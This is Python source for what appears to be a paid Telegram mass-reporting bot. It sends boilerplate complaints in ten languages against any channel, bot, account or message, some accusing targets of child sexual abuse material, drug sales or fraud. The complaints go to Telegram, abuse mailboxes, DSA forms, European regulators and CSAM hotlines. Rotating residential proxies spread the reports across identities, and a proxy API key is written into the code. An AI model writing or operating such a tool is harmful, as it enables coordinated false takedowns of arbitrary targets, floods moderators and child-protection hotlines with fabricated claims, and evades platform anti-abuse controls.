        "This account impersonates a real person, uses stolen photos and identity data, runs fake polls and fundraisers. Misleads users on a mass scale. Demand: mark as fake and permanently ban immediately.",
        # DE
        "Dieses Konto gibt sich als echte Person aus, nutzt gestohlene Fotos und Identitätsdaten, führt gefälschte Umfragen und Spendenaktionen durch. Massenhafte Täuschung. Ich fordere die Kennzeichnung als Fake und die sofortige dauerhafte Sperrung.",
        # ES
        "Esta cuenta se hace pasar por una persona real, usa fotos y datos de identidad robados y realiza encuestas y recaudaciones falsas. Engaña a los usuarios a gran escala. Exijo marcarla como falsa y bloquearla de forma permanente.",
        # FR
        "Ce compte se fait passer pour une personne réelle, utilise des photos et données d'identité volées, mène des sondages et collectes frauduleux. Il abuse des utilisateurs à grande échelle. Je demande son marquage comme faux et un bannissement permanent immédiat.",
        # IT
        "Questo account si finge una persona reale, usa foto e dati di identità rubati, organizza sondaggi e raccolte fondi false. Inganna gli utenti su larga scala. Richiedo la marcatura come falso e il bann permanente immediato.",
        # PT
        "Esta conta finge ser uma pessoa real, usa fotos e dados de identidade roubados, realiza pesquisas e arrecadações falsas. Engana os usuários em grande escala. Exijo marcá-la como falsa e banir permanentemente.",
        # PL
        "To konto podszywa się pod prawdziwą osobę, używa skradzionych zdjęć i danych tożsamości, prowadzi fałszywe ankiety i zbiórki. Masowo wprowadza użytkowników w błąd. Wymagam oznaczenia jako fałszywe i natychmiastowej trwałej blokady.",
        # TR
        "Bu hesap gerçek bir kişi gibi davranıyor, çalınmış fotoğraflar ve kimlik verileri kullanıyor, sahte anketler ve bağış kampanyaları düzenliyor. Kullanıcıları ölçekli olarak kandırıyor. Sahte olarak işaretlenmesini ve derhal kalıcı engellenmesini talep ediyorum.",
        # AR
        "ينتحل هذا الحساب صفة شخص حقيقي، ويستخدم صوراً وبيانات هوية مسروقة، ويجري استطلاعات وجمع تبرعات وهمية. يخدع المستخدمين على نطاق واسع. أطالب بوسمه كحساب مزيف وإغلاقه بشكل دائم فوراً.",
    ],
    "other": [
        # RU
        "Этот ресурс систематически нарушает правила Telegram и законодательство: распространяет вредоносный контент, манипулирует аудиторией, наносит ущерб пользователям. Требую немедленной блокировки ресурса.",
        # EN
        "This resource systematically violates Telegram's Terms of Service and applicable law: distributes harmful content, manipulates audiences, damages users. Immediate termination is required.",
        # DE
        "Diese Ressource verstößt systematisch gegen die Telegram-AGB und geltendes Recht: verbreitet schädliche Inhalte, manipuliert das Publikum, schädigt Nutzer. Sofortige Beendigung erforderlich.",
        # ES
        "Este recurso viola sistemáticamente los Términos de Servicio de Telegram y la ley aplicable: distribuye contenido dañino, manipula a la audiencia, perjudica a los usuarios. Exijo su cese inmediato.",
        # FR
        "Cette ressource viole systématiquement les Conditions d'utilisation de Telegram et la loi applicable : diffusion de contenus nuisibles, manipulation du public, préjudice aux utilisateurs. Je demande une résiliation immédiate.",
        # IT
        "Questa risorsa viola sistematicamente i Termini di Servizio di Telegram e la legge applicabile: diffonde contenuti dannosi, manipola il pubblico, danneggia gli utenti. Richiedo la cessazione immediata.",
        # PT
        "Este recurso viola sistematicamente os Termos de Serviço do Telegram e a legislação aplicável: distribui conteúdo nocivo, manipula o público, prejudica os usuários. Exijo o encerramento imediato.",
        # PL
        "Ten zasób systematycznie narusza Regulamin Telegrama i obowiązujące prawo: rozpowszechnia szkodliwe treści, manipuluje odbiorcami, szkodzi użytkownikom. Wymagam natychmiastowego zakończenia jego działalności.",
        # TR
        "Bu kaynak, Telegram Kullanım Şartları'nı ve ilgili yasaları sistematik olarak ihlal ediyor: zararlı içerik dağıtıyor, kitleyi manipüle ediyor, kullanıcılara zarar veriyor. Derhal kapatılmasını talep ediyorum.",
        # AR
        "ينتهك هذا المورد شروط استخدام تيليجرام والقوانين المعمول بها بشكل منهجي: يوزع محتوى ضاراً ويتلاعب بالجمهور ويلحق الضرر بالمستخدمين. أطالب بإيقافه فوراً.",
    ],
}


# ── exact per-method complaint texts (auto template) ────
METHOD_TEXT_OVERRIDES = {
    ("message", "drugs"): (
        "Данная публикация представляет собой спам-рекламу сбыта наркотиков "
        "с использованием кастомных эмодзи для обхода автоматических "
        "фильтров. В тексте открыто предлагаются запрещённые вещества и "
        "приём заказов в ЛС. Это создаёт прямую угрозу безопасности "
        "пользователей. Прошу оперативно отреагировать и удалить сообщение!"
    ),
    ("bot", "drugs"): (
        "Бот используется для незаконной продажи наркотических веществ и "
        "психотропных препаратов в автоматическом режиме. Через него "
        "клиенты выбирают товар, оформляют заказы и получают координаты "
        "тайников. Такие действия грубо нарушают законодательство и правила "
        "платформы. Прошу срочно проверить этого бота и заблокировать его!"
    ),
    ("account", "drugs"): (
        "Пользователь использует этот профиль для распространения "
        "наркотических средств и спам-рассылки с использованием "
        "декоративных символов для маскировки текста. Через аккаунт ведётся "
        "прямой приём заказов от покупателей. Подобная противоправная "
        "деятельность грубо нарушает правила платформы. Прошу принять "
        "незамедлительные меры и удалить аккаунт!"
    ),
    ("bot", "personal"): (
        "Бот предоставляет данные людей без их согласия. Через него можно "
        "получить конфиденциальную информацию включая номера телефонов и "
        "другие частные сведения. Такие действия нарушают право на "
        "приватность и могут использоваться для доксинга и преследование. "
        "Прошу проверить этого бота и принять меры включая его блокировку!"
    ),
}


# ── Bot method: Brown V2 fixed reasons and payloads ──
BOT_REASONS = {
    "personal": {
        "e": "🔒",
        "l": "Персональные данные",
        "cls": "personal",
        "text": (
            "Данный бот распространяет персональные данные пользователей: "
            "ИНН, СНИЛС, паспортные данные и телефоны. Прошу проверить "
            "и заблокировать бота."
        ),
    },
    "spam": {
        "e": "📣",
        "l": "Спам и реклама",
        "cls": "spam",
        "text": (
            "Бот рассылает массовые рекламные сообщения без согласия "
            "пользователей, навязывает ссылки и спам в личные чаты. "
            "Прошу проверить нарушение правил Telegram и заблокировать бота."
        ),
    },
    "fraud": {
        "e": "💰",
        "l": "Мошенничество",
        "cls": "fraud",
        "text": (
            "Бот выдает себя за официальный сервис и выманивает деньги или "
            "данные пользователей под видом оплаты и возврата средств. "
            "Прошу заблокировать мошеннического бота."
        ),
    },
    "violence": {
        "e": "💢",
        "l": "Насилие и угрозы",
        "cls": "violence",
        "text": (
            "Бот публикует и распространяет материалы со сценами жестокого "
            "насилия и угрозами расправы. Это нарушает правила Telegram. "
            "Прошу проверить и заблокировать бота."
        ),
    },
    "porn": {
        "e": "⛔",
        "l": "Порнография",
        "cls": "porn",
        "text": (
            "Бот распространяет порнографические материалы и предлагает их "
            "через автоматические сообщения без ограничения возраста. "
            "Прошу проверить и заблокировать бота."
        ),
    },
    "child": {
        "e": "👶",
        "l": "Контент о детях",
        "cls": "child",
        "text": (
            "Бот используется для распространения вредоносного контента "
            "с участием несовершеннолетних и вовлечения детей в переписку. "
            "Прошу срочно проверить и заблокировать бота."
        ),
    },
    "copyright": {
        "e": "📄",
        "l": "Авторские права",
        "cls": "copyright",
        "text": (
            "Бот незаконно распространяет авторские материалы: книги, фильмы, "
            "музыку и платный контент без разрешения правообладателей. "
            "Прошу заблокировать бота за нарушение авторских прав."
        ),
    },
    "drugs": {
        "e": "💊",
        "l": "Наркотики",
        "cls": "drugs",
        "text": (
            "Drug use promotion - mephedrone. Bot openly writes about injecting "
            "mephedrone. Violates Telegram rules against illegal drugs. "
            "Delete the bot."
        ),
    },
    "fake": {
        "e": "🤖",
        "l": "Фейковый аккаунт",
        "cls": "fake",
        "text": (
            "Бот выдает себя за другого человека, компанию или официальный "
            "сервис, использует чужие имя и аватар для обмана пользователей. "
            "Прошу проверить и заблокировать бота."
        ),
    },
    "sexwork": {
        "e": "💋",
        "l": "Реклама услуг 18+",
        "cls": "sexwork",
        "text": (
            "Бот рекламирует платные интим-услуги и собирает заявки через "
            "автосообщения. Такая реклама запрещена правилами Telegram. "
            "Прошу проверить и заблокировать бота."
        ),
    },
    "other": {
        "e": "📝",
        "l": "Прочее",
        "cls": "other",
        "text": (
            "Бот нарушает правила Telegram: рассылает вредоносные ссылки "
            "и вводит пользователей в заблуждение. Прошу проверить "
            "и заблокировать бота."
        ),
    },
}


def bot_reason_text(reason_key: str) -> str:
    """Fixed Brown payload for the bot method (unknown reason -> personal)."""
    return BOT_REASONS.get(reason_key, BOT_REASONS["personal"])["text"]


# ── channel-method: Brown V2 six categories, paired texts ──
CHANNEL_REASONS = {
    "personal": {"e": "\U0001f510", "l": "Персональные данные",
                 "cls": "personal"},
    "spam":     {"e": "\U0001f4e2", "l": "Спам / Мошенничество",
                 "cls": "spam"},
    "adult":    {"e": "\U0001f51e", "l": "18+ Контент", "cls": "adult"},
    "children": {"e": "\U0001f476", "l": "Детский контент",
                 "cls": "children"},
    "violence": {"e": "\U0001f4a5", "l": "Насилие / Экстремизм",
                 "cls": "violence"},
    "other":    {"e": "\U0001f4dd", "l": "Прочее", "cls": "other"},
}

CHANNEL_REASON_CLASSES = {
    "personal": InputReportReasonPersonalDetails,
    "spam": InputReportReasonSpam,
    "adult": InputReportReasonPornography,
    "children": InputReportReasonChildAbuse,
    "violence": InputReportReasonViolence,
    "other": InputReportReasonOther,
}

CHANNEL_FALLBACK_BYTES = {
    "personal": b"6", "spam": b"9", "adult": b"5",
    "children": b"2", "violence": b"3", "other": b"a",
}

CHANNEL_TEXTS = {
    "personal": [
        "Канал собирает и распространяет личные данные пользователей: ИНН, адреса, телефоны. Прошу заблокировать.",
        "This channel collects and distributes personal data: phone numbers, IDs, addresses. Please block.",
        "Канал публикует конфиденциальные данные пользователей без их согласия. Требую блокировки.",
        "Channel leaks private user data including phone numbers, home addresses and IDs. Block required.",
        "Канал незаконно распространяет персональные данные: паспорта, телефоны, адреса. Прошу заблокировать.",
        "This channel illegally distributes personal data: passports, phones, addresses. Please block.",
        "Канал публикует личные данные людей без согласия. Нарушает ToS. Прошу разобраться.",
        "Channel posts personal data of users without consent, violating Telegram ToS. Block it.",
    ],
    "spam": [
        "Канал распространяет массовый спам и мошеннические предложения. Прошу заблокировать.",
        "This channel distributes mass spam and fraudulent offers. Please block immediately.",
        "Канал рассылает спам-контент и обманывает пользователей. Требую блокировки.",
        "Channel is spreading spam and scam content to users. Immediate block required.",
        "Канал нарушает правила Telegram: массовый спам и мошенничество. Прошу разобраться.",
        "This channel violates Telegram ToS through mass spam and fraud. Please block.",
        "Канал используется для распространения спама и фишинга. Прошу заблокировать.",
        "Channel conducts phishing and spam campaigns against users. Block required.",
    ],
    "adult": [
        "Канал распространяет порнографический контент без верификации возраста. Прошу заблокировать.",
        "This channel distributes explicit adult content without age verification. Please block.",
        "Канал публикует контент 18+ без проверки возраста подписчиков. Требую блокировки.",
        "Channel posts pornographic material without age gates or consent. Immediate block needed.",
        "Канал рассылает неприемлемый контент для взрослых без ограничений. Прошу принять меры.",
        "This channel spreads adult content without age verification violating ToS. Please block.",
        "Канал нарушает ToS Telegram: публикует порнографию без верификации. Прошу заблокировать.",
        "Channel violates Telegram ToS by distributing adult content without age checks. Block it.",
    ],
    "children": [
        "Канал содержит и распространяет незаконный контент с несовершеннолетними. Требую блокировки.",
        "This channel distributes illegal content involving minors (CSAM). Block immediately.",
        "Канал публикует материалы сексуального насилия над детьми. Требую экстренной блокировки.",
        "Channel contains child sexual abuse material. Urgent block and report to authorities.",
        "Канал распространяет незаконный контент с участием детей. Это уголовно наказуемо. Заблокируйте.",
        "This channel spreads illegal CSAM content. Immediate removal and block required.",
        "Канал содержит детскую порнографию. Требую немедленного удаления и блокировки.",
        "Channel distributes child abuse material violating international law. Block immediately.",
    ],
    "violence": [
        "Канал публикует контент, пропагандирующий насилие и призывающий к жестокости. Прошу заблокировать.",
        "This channel promotes violence and incites users to commit violent acts. Please block.",
        "Канал распространяет материалы, пропагандирующие насилие и экстремизм. Требую блокировки.",
        "Channel spreads violent content and extremist propaganda. Immediate block required.",
        "Канал публикует призывы к насилию и жестокие материалы. Прошу принять меры.",
        "This channel incites violence and distributes harmful extremist content. Please block.",
        "Канал нарушает ToS Telegram: пропаганда насилия и жестокости. Прошу заблокировать.",
        "Channel violates Telegram ToS by promoting violence and extremism. Block required.",
    ],
    "other": [
        "Канал систематически нарушает правила Telegram и ведёт мошенническую деятельность. Прошу заблокировать.",
        "This channel systematically violates Telegram ToS and engages in fraud. Please block.",
        "Канал нарушает правила платформы и причиняет вред пользователям. Требую блокировки.",
        "Channel breaks Telegram rules and harms users through repeated violations. Block needed.",
        "Канал ведёт незаконную деятельность и нарушает ToS Telegram. Прошу разобраться.",
        "This channel conducts illegal activities and violates Telegram Terms of Service. Block it.",
        "Канал систематически нарушает правила и используется для обмана. Прошу заблокировать.",
        "Channel is used for systematic fraud and ToS violations. Immediate action required.",
    ],
}


def reason_meta(key: str) -> dict:
    """Label/icon for any reason key: channel categories, then the rest."""
    return CHANNEL_REASONS.get(key) or REASONS.get(key) or REASONS["other"]


def pick_comment(reason_key: str, method: str = "") -> str:
    """Strong auto-template for the category; falls back to 'other' pool.
    The leading entity noun is swapped to match the real target type
    (bot/channel/account) so a probiv-bot complaint never reads as a
    complaint about a channel or a person."""
    if method == "bot":
        return bot_reason_text(reason_key)
    _fixed = METHOD_TEXT_OVERRIDES.get((method, reason_key))
    if _fixed:
        return _fixed
    if method == "channel":
        # Brown pool: category texts + general mix, cut to 200
        pool = list(CHANNEL_TEXTS.get(reason_key) or [])
        pool += list(report_texts.GENERAL_TEXTS)
        if pool:
            return random.choice(pool)[:200]
        return report_texts.get_random_text(reason_key)
    pool = COMMENT_TEMPLATES.get(reason_key) or COMMENT_TEMPLATES["other"]
    return _swap_entity(random.choice(pool), method)


# entity nouns per language, grouped by what they describe — the earliest
# one in a template is its subject
_LANG_ENTITY = {
    "ru": {"channel": ["\u043a\u0430\u043d\u0430\u043b", "\u043a\u0430\u043d\u0430\u043b\u0435"],
           "account": ["\u0430\u043a\u043a\u0430\u0443\u043d\u0442", "\u0430\u043a\u043a\u0430\u0443\u043d\u0442\u0435"],
           "resource": ["\u0440\u0435\u0441\u0443\u0440\u0441"],
           "person": ["\u043f\u043e\u043b\u044c\u0437\u043e\u0432\u0430\u0442\u0435\u043b\u044c", "\u043f\u043e\u043b\u044c\u0437\u043e\u0432\u0430\u0442\u0435\u043b\u044f"]},
    "en": {"channel": ["channel"], "account": ["account"],
           "resource": ["resource"], "person": ["user", "person"]},
    "de": {"channel": ["kanal"], "account": ["konto"],
           "resource": ["ressource"], "person": ["nutzer", "person"]},
    "es": {"channel": ["canal"], "account": ["cuenta"],
           "resource": ["recurso"], "person": ["usuario", "persona"]},
    "fr": {"channel": ["canal"], "account": ["compte"],
           "resource": ["ressource"], "person": ["utilisateur", "personne"]},
    "it": {"channel": ["canale"], "account": ["account"],
           "resource": ["risorsa"], "person": ["utente", "persona"]},
    "pt": {"channel": ["canal"], "account": ["conta"],
           "resource": ["recurso"], "person": ["usu\u00e1rio", "pessoa"]},
    "pl": {"channel": ["kana\u0142"], "account": ["konto"],
           "resource": ["zas\u00f3b"], "person": ["u\u017cytkownik", "osoba"]},
    "tr": {"channel": ["kanal"], "account": ["hesap"],
           "resource": ["kaynak"], "person": ["kullan\u0131c\u0131", "ki\u015fi"]},
    "ar": {"channel": ["\u0627\u0644\u0642\u0646\u0627\u0629", "\u0642\u0646\u0627\u0629"],
           "account": ["\u0627\u0644\u062d\u0633\u0627\u0628", "\u062d\u0633\u0627\u0628"],
           "resource": ["\u0627\u0644\u0645\u0648\u0631\u062f", "\u0645\u0648\u0631\u062f"],
           "person": ["\u0627\u0644\u0645\u0633\u062a\u062e\u062f\u0645", "\u0645\u0633\u062a\u062e\u062f\u0645"]},
}

# method -> what the text should actually describe
_METHOD_ENTITY = {
    "bot": "bot", "channel": "channel", "profile": "account",
    "message": "message", "sticker": "sticker", "web": "",
}

# correct noun per language per target kind
_TARGET_NOUN = {
    "ru": {"bot": "\u0431\u043e\u0442", "channel": "\u043a\u0430\u043d\u0430\u043b",
           "account": "\u0430\u043a\u043a\u0430\u0443\u043d\u0442", "message": "\u0441\u043e\u043e\u0431\u0449\u0435\u043d\u0438\u0435",
           "sticker": "\u0441\u0442\u0438\u043a\u0435\u0440\u043f\u0430\u043a", "resource": "\u0440\u0435\u0441\u0443\u0440\u0441"},
    "en": {"bot": "bot", "channel": "channel", "account": "account",
           "message": "message", "sticker": "sticker pack", "resource": "resource"},
    "de": {"bot": "Bot", "channel": "Kanal", "account": "Konto",
           "message": "Nachricht", "sticker": "Stickerpaket", "resource": "Ressource"},
    "es": {"bot": "bot", "channel": "canal", "account": "cuenta",
           "message": "mensaje", "sticker": "paquete de stickers", "resource": "recurso"},
    "fr": {"bot": "bot", "channel": "canal", "account": "compte",
           "message": "message", "sticker": "pack de stickers", "resource": "ressource"},
    "it": {"bot": "bot", "channel": "canale", "account": "account",
           "message": "messaggio", "sticker": "pacchetto di sticker", "resource": "risorsa"},
    "pt": {"bot": "bot", "channel": "canal", "account": "conta",
           "message": "mensagem", "sticker": "pacote de stickers", "resource": "recurso"},
    "pl": {"bot": "bot", "channel": "kana\u0142", "account": "konto",
           "message": "wiadomo\u015b\u0107", "sticker": "zestaw naklejek", "resource": "zas\u00f3b"},
    "tr": {"bot": "bot", "channel": "kanal", "account": "hesap",
           "message": "mesaj", "sticker": "sticker paketi", "resource": "kaynak"},
    "ar": {"bot": "\u0628\u0648\u062a", "channel": "\u0627\u0644\u0642\u0646\u0627\u0629", "account": "\u0627\u0644\u062d\u0633\u0627\u0628",
           "message": "\u0627\u0644\u0631\u0633\u0627\u0644\u0629", "sticker": "\u062d\u0632\u0645\u0629 \u0627\u0644\u0645\u0644\u0635\u0642\u0627\u062a",
           "resource": "\u0627\u0644\u0645\u0648\u0631\u062f"},
}


# correct determiner per language per target kind (gender/case agreement)
_LANG_DET = {
    "de": {"channel": "Dieser", "account": "Dieses", "resource": "Diese",
           "bot": "Dieser", "message": "Diese", "sticker": "Dieses"},
    "es": {"channel": "Este", "account": "Esta", "resource": "Este",
           "bot": "Este", "message": "Este", "sticker": "Este"},
    "fr": {"channel": "Ce", "account": "Ce", "resource": "Cette",
           "bot": "Ce", "message": "Ce", "sticker": "Ce"},
    "it": {"channel": "Questo", "account": "Questo", "resource": "Questa",
           "bot": "Questo", "message": "Questo", "sticker": "Questo"},
    "pt": {"channel": "Este", "account": "Esta", "resource": "Este",
           "bot": "Este", "message": "Este", "sticker": "Este"},
    "pl": {"channel": "Ten", "account": "To", "resource": "Ten",
           "bot": "Ten", "message": "T\\u0119", "sticker": "Ten"},
}


# determiner -> language (for detecting which language a template is in)
_DET_LANG = {
    "dieser": "de", "dieses": "de", "diese": "de",
    "este": "es", "esta": "es",
    "ce": "fr", "cette": "fr",
    "questo": "it", "questa": "it",
    "ten": "pl", "to": "pl",
    "bu": "tr", "\u0434\u0430\u043d\u043d\u044b\u0439": "ru", "\u044d\u0442\u043e\u0442": "ru",
    "this": "en", "\u0647\u0630\u0627": "ar",
}


def _swap_entity(text: str, method: str) -> str:
    """Rewrite the subject noun of a template so it names the real target."""
    want = _METHOD_ENTITY.get(method or "")
    if not want or not text:
        return text
    low = text.lower()
    best = None
    for lg, kinds in _LANG_ENTITY.items():
        for k, words in kinds.items():
            for w in words:
                p = low.find(w)
                if p != -1 and (best is None or p < best[0]):
                    best = (p, lg, k)
    if not best:
        return text
    p, _, kind = best
    # language from the determiner right before the noun — disambiguates
    # words shared between languages ("kanal" is both de and tr).
    # whole-word match: "questa" must not match the es determiner "esta"
    lg = None
    prefix_tokens = low[max(0, p - 20):p].split()
    if prefix_tokens:
        last_tok = prefix_tokens[-1]
        for det, dlg in _DET_LANG.items():
            if last_tok == det:
                lg = dlg
                break
    if not lg:
        lg = best[1]
        for hint, hlg in (("cuenta", "es"), ("conta", "pt"),
                          ("hesap", "tr"), ("kana\u0142", "pl")):
            if hint in low:
                lg = hlg
                break
    if kind == want:
        return text
    repl = _TARGET_NOUN.get(lg, {}).get(want)
    if not repl:
        return text
    dets = _LANG_DET.get(lg) or {}
    det_old = dets.get(kind) or ""
    det_new = dets.get(want) or ""
    # every spelling of this entity noun across languages (the matched word
    # may belong to a different language than the detected determiner)
    kind_words = [w for kinds in _LANG_ENTITY.values()
                  for w in kinds.get(kind, [])]
    out = text

    def _fix(m, r=repl):
        return r if m.group(0)[0].islower() else r[0].upper() + r[1:]

    # determiner + noun as one unit first (gender/case agreement)
    if det_old and det_new:
        for w in kind_words:
            for d_o, d_n in ((det_old, det_new),
                             (det_old.lower(), det_new.lower()),
                             (det_old[0].upper() + det_old[1:],
                              det_new[0].upper() + det_new[1:])):
                out = re.sub(re.escape(d_o + " " + w),
                             lambda m, dn=d_n, r=repl: (
                                 dn + " " + (r if m.group(0)[len(d_o) + 1].islower()
                                             else r[0].upper() + r[1:])),
                             out, flags=re.IGNORECASE)
    # then any bare leftover noun
    for w in kind_words:
        out = re.sub(re.escape(w), _fix, out, flags=re.IGNORECASE)
    return out


LINK_RE = re.compile(
    r"(?:https?://)?(?:t\.me|telegram\.me)/(?:c/)?(\w+)(?:/(\d+))?", re.I
)

METHODS = {
    "web":      {"e": "\U0001f310", "l": "Web",
                 "hint": "\u0412\u0441\u0442\u0430\u0432\u044c\u0442\u0435 \u0441\u0441\u044b\u043b\u043a\u0443 \u0438\u043b\u0438 @username:\n\u2022 <code>t.me/username</code>\n\u2022 <code>@username</code>"},
    "bank":     {"e": "\U0001f3e6", "l": "\u0411\u0430\u043d\u043a (115-\u0424\u0417)",
                  "hint": "\u0417\u0430\u044F\u0432\u043A\u0430 \u043D\u0430 \u0431\u043B\u043E\u043A\u0438\u0440\u043E\u0432\u043A\u0443 \u043A\u0430\u0440\u0442\u044B \u043F\u043E 115-\u0424\u0417."},
    "mail":     {"e": "\U0001f4e7", "l": "Mail (abuse)",
                  "hint": "Жалобы письмами на abuse/support/dmca/stopCA@telegram.org\n• цель: ссылка или @username\n• тексты шаблонные, уникальные"},
    "bot":      {"e": "🤖", "l": "Bot",
                  "hint": "Цель — бот: @username или t.me/ссылка."},
    "channel":  {"e": "📢", "l": "Канал",
                  "hint": "Цель — канал: t.me/username или @username.\nЕсли в ссылке есть ID поста (t.me/user/123) — жалоба уйдёт на пост."},
    "message":  {"e": "💬", "l": "Сообщение",
                 "hint": "Пришли ссылку на сообщение."},
    "telegraph": {"e": "\U0001f4dd", "l": "Telegraph",
                  "hint": "Пришли ссылку на статью: <code>telegra.ph/...</code>"},
    "account":   {"e": "\U0001f464", "l": "Аккаунт",
                  "hint": "Цель — аккаунт: @username или t.me/ссылка."},
    "manual":    {"e": "\U0001f6e0", "l": "Ручной",
                  "hint": "Ручное удаление через @eraser_support, предоплата 240 ⭐."},
    "dsa":       {"e": "\U0001f1e6\U0001f1fa", "l": "DSA",
                  "hint": "Отправка жалобы через DSA (премиум)."},
    "reg":       {"e": "🗳", "l": "Регуляторы",
                  "hint": "Жалоба уйдёт напрямую в государственный регулятор.\n"
                          "Страну и площадку бот выберет сам по причине:\n"
                          "• CSAM — IWF (Великобритания), затем Германия\n"
                          "• порно, насилие, наркотики — LfM NRW (Германия)\n"
                          "• мошенничество — jugendschutz.net (Германия)\n"
                          "• персональные данные — Point de Contact (Франция)\n\n"
                          "Пришли цель: <code>https://…</code>, @username или t.me/…"},
    "reg_de":    {"e": "🇩🇪", "l": "LfM NRW",
                  "hint": "Жалоба уйдёт в медиарегулятор земли Северный Рейн-Вестфалия."},
    "reg_ju":    {"e": "🇩🇪", "l": "jugendschutz.net",
                  "hint": "Жалоба уйдёт в профильный орган по молодёжной защите, "
                          "работает по Telegram."},
    "reg_fs":    {"e": "🇩🇪", "l": "FSM",
                  "hint": "Жалоба уйдёт в FSM-Beschwerdestelle (немецкий "
                          "саморегулятор)."},
    "reg_at":    {"e": "🇦🇹", "l": "Stopline",
                  "hint": "Жалоба уйдёт в австрийский хотлайн Stopline."},
    "reg_ch":    {"e": "🇨🇭", "l": "clickandstop.ch",
                  "hint": "Жалоба уйдёт в швейцарский центр по сексуализированному "
                          "насилию."},
    "reg_uk":    {"e": "🇬🇧", "l": "IWF",
                  "hint": "Жалоба уйдёт в IWF — только материалы с детьми."},
    "reg_fr":    {"e": "🇫🇷", "l": "Point de Contact",
                  "hint": "Жалоба уйдёт во французский регулятор Point de Contact.\n"
                          "Сайт периодически недоступен — при ошибке используй «Почта»."},
    "auto":      {"e": "⚡", "l": "Авто - определение",
                  "hint": "Пришли @username, t.me/ссылку или ID.\n"
                          "Бот определит тип цели и выберет\n"
                          "оптимальную комбинацию методов."},
    "universal": {"e": "♾", "l": "Универсальный",
                  "hint": "Цель: <code>@username</code> или <code>t.me/…</code>.\n"
                          "Бот запустит все автоматические методы сразу: "
                          "отчёты, web, mail, DSA и регуляторы.\n"
                          "Снос сессий не входит — это отдельный метод."},
}

PREMIUM_METHODS = {"web", "mail", "bank", "telegraph", "dsa", "auto"}

# юзеры для которых premium — дополнение к базовой, а не замена
_PREM_REQUIRES_BASE: set[int] = {8905108383}

_ACCT_REASON_MAP: dict[str, type] = {
    "spam":     InputReportReasonSpam,
    "fake":     InputReportReasonFake,
    "violence": InputReportReasonViolence,
    "fraud":    InputReportReasonFake,
    "other":    InputReportReasonSpam,
}


def _has_base_sub(subs: dict, user_id: int) -> bool:
    """Активная базовая подписка (until > now или forever), без учёта premium."""
    rec = subs.get(str(user_id), {})
    return bool(rec.get("forever") or float(rec.get("until") or 0) > time.time())


def _visible_plans(user_id: int, subs: dict) -> list[tuple[str, dict]]:
    """Only the shop's own five plans, in fixed order.

    Custom day packs a person bought earlier are kept in SUB_PLANS for their
    invoice callbacks, but they must never leak into everyone's price list —
    that is how the menu grew duplicates like 2 дн. / 13 дн.
    """
    plans = [(k, SUB_PLANS[k]) for k in BASE_PLAN_KEYS if k in SUB_PLANS]
    if user_id in _PREM_REQUIRES_BASE and not _has_base_sub(subs, user_id):
        plans = [(k, v) for k, v in plans if k != "prem"]
    return plans


def has_premium(subs: dict, user_id: int) -> bool:
    if user_is_admin(user_id):
        return True
    rec = subs.get(str(user_id), {})
    if not rec.get("premium"):
        return False
    return bool(rec.get("forever") or float(rec.get("until") or 0) > time.time())


_VARIANTS_CACHE: dict[str, list[str]] = {}
_BODY_CACHE: dict[str, str] = {}


# ручной метод: предоплата звёздами, ценник в USD/RUB
MANUAL_STARS = 216
STAR_USD = float(os.getenv("STAR_USD", "0.013"))


def manual_price() -> tuple[float, float]:
    usd = round(MANUAL_STARS * STAR_USD, 2)
    return usd, round(usd * CLOUDTIPS_RATE)


# ── proxy loader ────────────────────────────────────────
PROXY_TYPE_MAP = {
    "socks5": python_socks.ProxyType.SOCKS5,
    "socks4": python_socks.ProxyType.SOCKS4,
    "http":   python_socks.ProxyType.HTTP,
}


def parse_proxy(raw: str) -> tuple | None:
    raw = raw.strip()
    if not raw or raw.startswith("#"):
        return None
    p = urlparse(raw)
    scheme = p.scheme.lower()
    if scheme not in PROXY_TYPE_MAP:
        return None
    return (
        PROXY_TYPE_MAP[scheme],
        p.hostname,
        p.port or 1080,
        True,
        p.username,
        p.password,
    )


def load_proxies() -> list[tuple]:
    if not PROXIES_FILE.exists():
        return []
    lines = PROXIES_FILE.read_text(encoding="utf-8").splitlines()
    return [px for line in lines if (px := parse_proxy(line))]


# \u2500\u2500 paid static proxies (PRIMARY pin pool) \u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500\u2500
# sessions ALWAYS ride paid static IPs; the free farm pool is frozen
# fallback only (used while the paid pack is empty). Format per line:
# socks5://user:pass@host:port
PAID_PROXIES_FILE = Path(__file__).parent / "paid_proxies.txt"

# ── GhostProxies gateway (sticky residential per session) ──
GHOST_PROXY_HOST = (os.getenv("GHOST_PROXY_HOST") or "gate.ghostproxies.net").strip()
GHOST_PROXY_PORT = int((os.getenv("GHOST_PROXY_PORT") or "1080").strip() or "1080")
GHOST_PROXY_POOL = (os.getenv("GHOST_PROXY_POOL") or "mob-any").strip()
GHOST_PROXY_API_KEY = (os.getenv("GHOST_PROXY_API_KEY") or "gp_0026d149003fdd747213ae10e091b858272cfb58121db61a").strip()
GHOST_PROXY_TTL = int((os.getenv("GHOST_PROXY_TTL") or "86400").strip() or "86400")
# exact SOCKS5 username from the panel, when its format does not match ours
GHOST_PROXY_USER = (os.getenv("GHOST_PROXY_USER") or "").strip()


# gateway health: a dead/expired key must not zero the whole proxy pool.
# None = not probed yet, True = key accepted, False = rejected (fall back).
_GHOST_ALIVE: bool | None = None
# same for the paid static: connection refused must not pin every session
# to a dead IP. None = unprobed, True = routes, False = dark.
_PAID_ALIVE: bool | None = None


def ghost_enabled() -> bool:
    if not (GHOST_PROXY_API_KEY and GHOST_PROXY_HOST):
        return False
    # the dashboard renders "gp_loading_private_key" while the key is still
    # loading; pasted as-is it authenticates nowhere, so treat it as unset
    if GHOST_PROXY_API_KEY.startswith("gp_loading"):
        return False
    return _GHOST_ALIVE is not False


def _ghost_sid(name: str) -> str:
    raw = re.sub(r"[^a-zA-Z0-9]", "", str(name or "sess"))[:12]
    if len(raw) < 6:
        raw = (raw + hashlib.sha1(str(name).encode()).hexdigest())[:12]
    return raw.lower()


def ghost_proxy_for_session(name: str) -> tuple | None:
    """Deterministic sticky GhostProxies exit per session name."""
    if not ghost_enabled():
        return None
    sid = _ghost_sid(name)
    # panel formats differ (mob-any-Lsid-<sid>-TTL-<t>, mob-any-sid-<id>);
    # GHOST_PROXY_USER pins the exact string the panel gave you
    user = GHOST_PROXY_USER or (
        f"{GHOST_PROXY_POOL}-Lsid-{sid}-TTL-{GHOST_PROXY_TTL}")
    return parse_proxy(
        f"socks5://{user}:{GHOST_PROXY_API_KEY}@{GHOST_PROXY_HOST}:{GHOST_PROXY_PORT}")


async def ghost_probe(timeout: float = 8.0) -> bool:
    """SOCKS5 greeting + RFC1929 auth straight against the gateway.

